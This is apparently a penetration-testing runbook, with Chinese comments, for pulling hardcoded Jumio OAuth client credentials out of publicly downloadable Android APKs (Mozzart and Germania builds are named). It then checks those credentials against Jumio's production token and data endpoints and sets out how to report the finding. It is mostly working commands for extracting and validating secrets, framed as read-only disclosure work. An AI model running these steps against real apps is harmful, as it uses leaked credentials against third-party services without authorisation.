# ===== 0) 前置 =====
# - 目标 Android 安装包可公开下载（品牌自有 CDN / 匿名可读 S3 桶最常见）
# - 工具：curl、unzip、jadx 或 androguard(4.x)
# - 能直连 auth.emea-1.jumio.ai:443；本机有系统代理时全命令加 --noproxy '*'（否则拿到的是代理错误页）

# ===== 1) 取 APK =====
curl -sSL -o app.apk 'https://<cdn>/<app>.apk'
ls -l app.apk        # 期望 application/vnd.android.package-archive 大小的真实包，不是 HTML 错误页
unzip -o app.apk 'classes*.dex' -d dex/

# ===== 2) 从 dex 定位硬编码凭据（两条路，任选）=====
# 2a) 字符串直搜（快）：Jumio client_id 常是 25 位左右小写字母数字
grep -a -oE '"/?[a-z0-9]{20,28}"' dex/classes*.dex | sort -u | head -50
# 2b) 反编译看调用链（准）
jadx -d out app.apk >/dev/null 2>&1
grep -rn 'getJumioCredentials\|Credentials.basic\|jumio' out/sources | head -30
# 期望命中形如：
#   MarketConfigImpl.getJumioCredentials() {
#       return okhttp3.Credentials.basic("<client_id>", "<client_secret>");
#   }
#   ExternalApiService.createJumioToken(@Url url, @Header("Authorization") String auth, @Body body);
#   调用点 body = grant_type=client_credentials，url = https://auth.emea-1.jumio.ai/oauth2/token
#
# 2c) androguard 精确取指令（本例用过的写法，4.1.x）
# python3 - <<'EOF'
# from androguard.core.dex import DEX
# d = DEX(open('dex/classes3.dex','rb').read())
# for c in d.get_classes():
#   if 'MarketConfigImpl' in c.get_name():
#     for m in c.get_methods():
#       if m.get_name() == 'getJumioCredentials':
#         print(c.get_name())
#         for i in m.get_code().get_bc().get_instructions(): print(i.get_output())
# EOF
# 期望：
#   const-string v0, "<client_id>"
#   const-string v1, "<client_secret>"
#   invoke-static v0, v1, Lokhttp3/Credentials;->basic
#
# 注意：不同 flavor（beta/prod、不同国家站点/品牌）各带一套凭据，必须逐包提取分别验活。
# 同一集团实测样本（2026-11）：
#   Mozzart-beta.apk        -> classes3.dex  MarketConfigImpl.getJumioCredentials() -> client A（376tcokr…）
#   GermaniaAndroid.apk     -> classes3.dex  MarketConfigImpl.getJumioCredentials() -> client B（smp6tv2r…）
#   两者 iss 同属 cognito eu-west-1_<pool>，但 client_id 不同 = 同池两套 app client，轮换要覆盖所有品牌。
#   同桶 MAK/MT 的 getJumioCredentials() 返回 null；Mozzart-v3 生产包已无 jumio.ai 字符串（旁证该集成下线）。

# ===== 3) 阳性验证（凭据是否被 Jumio 生产 OAuth 接受）=====
CID='<client_id>'
CSEC='<client_secret>'
B64=$(printf '%s' "$CID:$CSEC" | base64 -w0)
curl -sS -i --noproxy '*' -X POST https://auth.emea-1.jumio.ai/oauth2/token \
  -H 'User-Agent: <app_ua>' \
  -H 'Accept: application/json' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H "Authorization: Basic $B64" \
  --data 'grant_type=client_credentials'
# 200 -> {"access_token":"eyJ...","expires_in":3600,"token_type":"Bearer"}  = 真凭据，事成立
# 断言 token 内容（scope 决定能干什么）：
TOK=$(curl -sS --noproxy '*' -X POST https://auth.emea-1.jumio.ai/oauth2/token \
  -H 'Content-Type: application/x-www-form-urlencoded' -H "Authorization: Basic $B64" \
  --data 'grant_type=client_credentials' | sed -n 's/.*"access_token":"\([^"]*\)".*/\1/p')
echo "$TOK" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | python3 -m json.tool
# 期望 payload: scope="transactions/acquisition transactions/retrieval"、client_id/sub=<client_id>、
#              iss=https://cognito-idp.<region>.amazonaws.com/<pool>

# ===== 4) 阴性对照（必做，否则无法排除端点无条件 200）=====
curl -sS -i --noproxy '*' -X POST https://auth.emea-1.jumio.ai/oauth2/token \
  -H "Authorization: Basic $(printf '%s' "$CID:wrongsecretwrongsecretwrongsecret" | base64 -w0)" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'grant_type=client_credentials'
# 400 {"error":"invalid_client","error_description":"invalid_client_secret"}
#   -> 对照成立，第 3 步是真实鉴权通过
# 400 invalid_client（不带 error_description）
#   -> 多半是 Basic 头像被代理/curl 改写，或 client_id 本身不存在

# ===== 5) 数据面：只读探边界，别去读他人 KYC =====
curl -sS -i --noproxy '*' https://api.emea-1.jumio.ai/api/v1/accounts -H "Authorization: Bearer $TOK"
curl -sS -i --noproxy '*' https://account.emea-1.jumio.ai/api/v1/accounts -H "Authorization: Bearer $TOK"
curl -sS -i --noproxy '*' https://retrieval.emea-1.jumio.ai/api/v1/accounts -H "Authorization: Bearer $TOK"
# 401 {"type":"about:blank","title":"Unauthorized","status":401,"detail":"ACCOUNT_DISABLED"}
#     -> 凭据有效，但该 Jumio 租户被禁用；影响上限到此为止，报告按「凭据有效/数据面不可用」写
# 401 "Unauthorized: Bad credentials"
#     -> token 未被该主机接受：检查主机 region 后缀是否与 auth 域一致（emea-1 / us-1 / apac-1）
# 200
#     -> 租户已启用，transactions/retrieval 面即暴露，此时才做影响评估（创建/读取 KYC 事务）
#
# region 旁路实测结论（两套 client 一致）：api.apac-1 -> 401 USER_NOT_FOUND；us-1 系列 DNS 不可达；
# *.sandbox.jumio.ai -> 502；/.well-known/openid-configuration、/oauth2/introspect、/oauth2/userinfo -> 网关 403 Forbidden。

# ===== 6) 排除误判 =====
# 6a) 确认这套凭据不是目标自有 API 的凭据
curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' \
  -X POST 'https://<target-api>/extern/session-create' -H "Authorization: Basic $B64" -d '{}'
curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' \
  -X POST 'https://<target-api>/extern/session-create' -d '{}'
# 两个响应码与字节数完全相同 -> 该凭据仅对 Jumio 生效，不要写成「可登录主站」
# 6b) 不是 legacy Netverify 的 token/secret
curl -sS -i 'https://api.netverify.com/api/netverify/v2/accounts' -H "Authorization: Basic $B64"
# 401 {"message":"Unauthorized: Bad credentials"} -> 两套体系不通用
# 6c) 别指望用请求 scope 扩权
# -d 'grant_type=client_credentials&scope=admin' 仍 200，但 token 内 scope 恒为客户端配置的两项（Cognito 忽略请求 scope）。

# ===== 判据汇总 =====
# 200 access_token                        = 硬编码生产凭据成立（medium，凭据类）
# 400 invalid_client_secret（对照）        = 端点确实鉴权
# 401 ACCOUNT_DISABLED（数据面）           = 有效但租户禁用，限制影响上限，不等于凭据无效
# 401 USER_NOT_FOUND                      = client 不被该 region 的池识别
# ===== 常见失败原因 =====
# 400 invalid_client      : secret 提取错（dex 字符串被拆分/混淆、混用了另一 flavor 的配对）；base64 误加了换行或冒号前后有空格
# 401 Bad credentials     : auth 域与数据域 region 不一致；token 过期（expires_in=3600）
# 返回 HTML/5xx           : 走了系统代理；加 --noproxy '*' 重试
# 200 但无 expires_in     : 命中的不是 Jumio 的 OAuth 前端（企业 SSO/Cognito 直连），换回 auth.<region>.jumio.ai
# ===== 报告写法 =====
# 只说三件事：凭据来源（APK 公开可取 + 类/方法名 + 所属品牌）、OAuth 层被接受（200 + scope）、数据面状态（ACCOUNT_DISABLED/200）。
# secret 不回显（<REDACTED>），client_id 可留标识；同一集团多套 client 要写清「轮换需覆盖 N 个品牌」。
# 清理：全过程只做 OAuth 换 token + 只读 GET，不创建事务、不读取任何 KYC 数据。